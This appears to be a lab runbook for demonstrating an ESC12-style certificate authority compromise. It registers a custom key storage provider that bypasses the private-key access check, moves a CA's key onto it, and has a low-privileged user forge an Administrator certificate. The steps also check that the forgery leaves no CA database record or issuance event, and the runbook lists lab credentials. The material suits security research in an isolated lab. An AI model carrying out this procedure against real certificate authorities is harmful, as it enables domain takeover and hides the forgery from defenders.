# LAB-CHECKLIST: MockKSP / ESC12 on CA01

Runbook for the lab wave. Everything here happens inside `lab.local` on CA01.
The build and the source review are already done; this file is what to execute
and what evidence to keep.

- CA01: `10.0.0.11`, Windows Server, CA common name `LAB-CA01-CA`
- alice: `LAB\alice` / `P@ssw0rd` (domain user, local logon on CA01)
- Administrator: `LAB\Administrator` / `P@ssw0rd`
- Source folder to copy to CA01: `mockksp/` as `C:\lab\mockksp\`
- Evidence folder: `C:\lab\evidence\esc12-mockksp\`

Expected total time: 20 to 30 minutes, including the CA restarts.

## 0. Copy the build to CA01

From the host, copy the whole `mockksp` folder to `C:\lab\mockksp`.
Confirm on CA01:

```powershell
Get-ChildItem C:\lab\mockksp\bin
# mockksp.dll, mockksp-broker.exe, ksptest.exe
```

If the binaries are missing, build in WSL with `./build.sh` and copy again.

## 1. Baseline and negative control (as alice)

Do this **before** registering MockKSP. It is the control that shows the
Microsoft Software KSP refuses a normal user, which is the behaviour MockKSP
removes.

As Administrator, export the public CA certificate once:

```powershell
certutil -ca.cert C:\lab\LAB-CA01-CA.cer
```

As **alice** (normal PowerShell, not elevated):

```powershell
whoami
# lab\alice
([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole('Administrators')
# False  <- the premise, keep this output as evidence

certutil -addstore -user my C:\lab\LAB-CA01-CA.cer
certutil -csp "Microsoft Software Key Storage Provider" -repairstore -user my LAB-CA01-CA
```

Expected: `-addstore` succeeds; `-repairstore` fails because the machine key
ACL excludes alice. Record the exact error text. This is the ESC12 baseline
from `research/esc12.md` (lab notes, not published).

Then remove the certificate from alice's store so the positive test starts
clean:

```powershell
certutil -delstore -user my LAB-CA01-CA
```

## 2. Register MockKSP (as Administrator)

```powershell
cd C:\lab\mockksp\scripts
Set-ExecutionPolicy -Scope Process Bypass -Force
.\Register-MockKsp.ps1
```

Expected output, in order:

- `[2/6]` lists the values it mirrors from the Microsoft Software KSP key,
  including `Type`;
- `[3/6] registration written`;
- `[4/6]` service installed and started;
- `[5/6] ping status=0x00000000 broker_pid=<pid>`;
- `[6/6] [OK] MockKSP is listed by CngProvider.Providers`.

Verification:

```powershell
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Cryptography\Providers\MockKSP'
# Image must be C:\ProgramData\MockKSP\bin\mockksp.dll, Type must match the MS SCP value

Get-Service MockKspBroker
# Running

C:\ProgramData\MockKSP\bin\mockksp-broker.exe ping
Get-Content C:\ProgramData\MockKSP\broker.log -Tail 5
```

Expected log line: `broker starting (pid ...) pipe=\\.\pipe\mockksp-broker`.

Smoke test (no key needed yet):

```powershell
C:\lab\mockksp\bin\ksptest.exe C:\ProgramData\MockKSP\bin\mockksp.dll
```

Expected: `table version: 1.0`, every `PASS`, `RESULT: OK`.

## 3. Confirm the negative control still holds

As alice, with MockKSP registered but the CA still on MS SCP, the direct
attempt must still fail:

```powershell
certutil -addstore -user my C:\lab\LAB-CA01-CA.cer
certutil -csp "Microsoft Software Key Storage Provider" -repairstore -user my LAB-CA01-CA
# still fails: the key ACL has not changed
certutil -csp MockKSP -repairstore -user my LAB-CA01-CA
```

The MockKSP attempt at this point should succeed **if the broker can open the
CA key by name**, because the CA key already exists in the machine store. This
is the crucial intermediate result: the provider is what changes the outcome,
not the CA configuration.

Expected: MockKSP `-repairstore` succeeds, `certutil -store -user my
LAB-CA01-CA` now reports `Private key is available`.

If it fails here, stop and go to triage item T2 before touching the CA.

## 4. Move the CA to MockKSP (as Administrator)

Record the baseline first:

```powershell
certutil -getreg CA\CSP
certutil -getreg CA\KeyContainer
```

Then:

```powershell
cd C:\lab\mockksp\scripts
.\Move-CaKeyToMockKsp.ps1
```

Expected:

- `[1/6]` prints the current provider (`Microsoft Software Key Storage
  Provider`) and the key container name;
- `[2/6]` writes `C:\ProgramData\MockKSP\state\CaConfig-<stamp>.reg` and
  `CA-<stamp>.cer`, plus `restore.json`;
- `[3/6]` broker `open-key "<container>" status=0x00000000`;
- `[5/6]` CertSvc restarts and reaches Running;
- `[6/6] certutil -getreg CA\CSP` shows `Provider = MockKSP`;
- `certutil -ping` answers;
- `certutil -CRL` succeeds (the CA signed a CRL through MockKSP).

The CRL result is the proof that the mock is a faithful proxy: the CA service
uses it for real issuance work.

Optional issuance test: request any certificate with the Web enrolment
interface or `certreq -submit` and confirm the request is issued and appears in
`certsrv.msc`. Keep the request ID.

## 5. The ESC12 demo (as alice, not elevated)

```powershell
whoami
# lab\alice
cd C:\lab\mockksp\scripts
.\Invoke-Esc12Demo.ps1 -CaCert C:\lab\LAB-CA01-CA.cer
```

Expected sequence:

1. `[1]` addstore succeeds.
2. `[2]` `-repairstore` succeeds; `HasPrivateKey: True`; RSA key size printed.
3. `[3]` forged certificate created; serial `1122334455667788`; SID printed.
4. `[4]` `chain valid: True`, with the forged leaf and `LAB-CA01-CA` above it.
5. `[5]` `certutil -view -restrict "SerialNumber=1122334455667788"` prints
   `0 rows` (or fails on CA database read rights, in which case run it as
   Administrator afterwards and keep that output instead).

Artifacts land in `%USERPROFILE%\esc12-demo\`.

## 6. Evidence to capture

| # | Evidence | Command or source | What it proves |
|---|---|---|---|
| 1 | alice is not admin | `whoami`, IsInRole output | the premise is a low-privileged shell |
| 2 | MS SCP repairstore fails | step 1 output | baseline ESC12 control |
| 3 | MockKSP repairstore succeeds | step 3 output, `Private key is available` | the provider skips the caller check |
| 4 | ksptest PASS block | `ksptest.exe` | the DLL exports a valid KSP table |
| 5 | CA runs on MockKSP and signs a CRL | `certutil -getreg CA\CSP`, `certutil -CRL` | the mock is a faithful proxy, not a stub |
| 6 | forged cert and chain | step 5 output, `.cer` in `%USERPROFILE%\esc12-demo` | arbitrary certificate signed by the CA key |
| 7 | serial absent from CA DB | `certutil -view -restrict ...` | deniability: no CA database record |
| 8 | broker log line for alice | `C:\ProgramData\MockKSP\broker.log` | the low-priv account performed the signature |
| 9 | no 4886/4887 at forge time | Security log on CA01 around the timestamp | no CA-side issuance event |

For 9, capture the Security log window before and after step 5:

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4886,4887,4888} -MaxEvents 20
```

Expected: no event with the forged serial or the demo timestamp. This is the
ESC12 detection gap, measured rather than asserted.

The broker log is the strongest artefact. A line like

```
SIGN key="<container>" caller="LAB\alice (pid 1234, S-1-5-21-...)" status=0x00000000
```

is direct evidence that a non-admin used the CA key.

## 7. Rollback and cleanup (as Administrator)

```powershell
cd C:\lab\mockksp\scripts
.\Move-CaKeyToMockKsp.ps1 -Rollback
certutil -getreg CA\CSP      # back to Microsoft Software Key Storage Provider
certutil -ping

.\Unregister-MockKsp.ps1
```

Then, as alice:

```powershell
certutil -delstore -user my LAB-CA01-CA
Remove-Item -Recurse -Force $env:USERPROFILE\esc12-demo
```

Remove `C:\lab\evidence\...` only after it has been copied off the VM.

## 8. Failure triage

**T1. `certutil -csp MockKSP` says the provider is unknown.**
Confirm `CngProvider::Providers` lists it and that `Image` points at the
installed DLL. If the list is right but certutil still fails, this build's
certutil may require a legacy CSP for `-csp`. Record the error text; the
fallback is to call the KSP through CNG directly (`ksptest.exe` with a key
name) and document the certutil limitation.

**T2. `-repairstore` fails through MockKSP.**
Run, as alice: `certutil -csp MockKSP -key`, `certutil -store -user my
LAB-CA01-CA`, and `Get-Content C:\ProgramData\MockKSP\broker.log -Tail 20`.
If the broker log shows `OPEN_KEY ... status=0x80090010` (NTE_PERM), the broker
opened the wrong scope. If it shows no entry, certutil never reached the KSP.
If `-key` lists the CA container, enumeration works and the problem is the
repairstore lookup; retry with the serial.

**T3. CertSvc does not start after the provider switch.**
The script rolls back automatically. Read the Application log for the NCrypt
error. The usual causes are a property CertSvc requires that returns
`NTE_NOT_SUPPORTED`, or a legacy CryptoAPI call. Keep the CA on MS SCP and
record the finding: it is a real limit of the mock, not a failure of the ESC12
argument.

**T4. Repairstore succeeds but `HasPrivateKey` is false.**
The association did not persist. Check `certutil -store -user my LAB-CA01-CA`
for the key container and provider name it recorded, and compare with
`certutil -getreg CA\KeyContainer`. If they differ, pass the container
explicitly and record the mismatch.

**T5. Signature works but chain validation fails.**
Compare the CA certificate used for validation with the one in the user store
by thumbprint. A stale CA certificate from an earlier rebuild is the usual
cause.

## 9. Definition of done for this block

- Build verified in WSL: three binaries, export present.
- `ksptest.exe` passes on CA01.
- Negative control (MS SCP) fails as alice, positive path (MockKSP) succeeds.
- CA issues normally through MockKSP (CRL plus one issued certificate).
- Forged certificate for Administrator, chosen serial, absent from the CA DB.
- Broker log shows alice's SID signing with the CA key.
- Rollback restored MS SCP and the CA is healthy.

Anything short of that is recorded as partial with the failing step number, not
smoothed over.
